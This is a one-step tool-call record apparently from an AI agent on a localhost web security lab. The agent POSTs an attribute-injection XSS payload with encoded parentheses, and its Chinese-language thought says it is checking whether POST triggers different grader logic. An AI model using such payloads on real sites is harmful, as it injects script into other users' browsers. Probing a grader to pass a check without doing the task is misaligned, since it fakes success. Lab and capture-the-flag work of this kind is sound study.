# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 尝试POST提交检查是否有不同验证通道

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 检查POST是否触发不同grader逻辑","directly_call_identifier":"post_page_xss_payload","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"POST","post-params":"name=x\" onerror=alert\u0026#40;'XSS'\u0026#41; x=\"","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32833/page"},"human_readable_thought":"尝试POST提交检查是否有不同验证通道"}
```

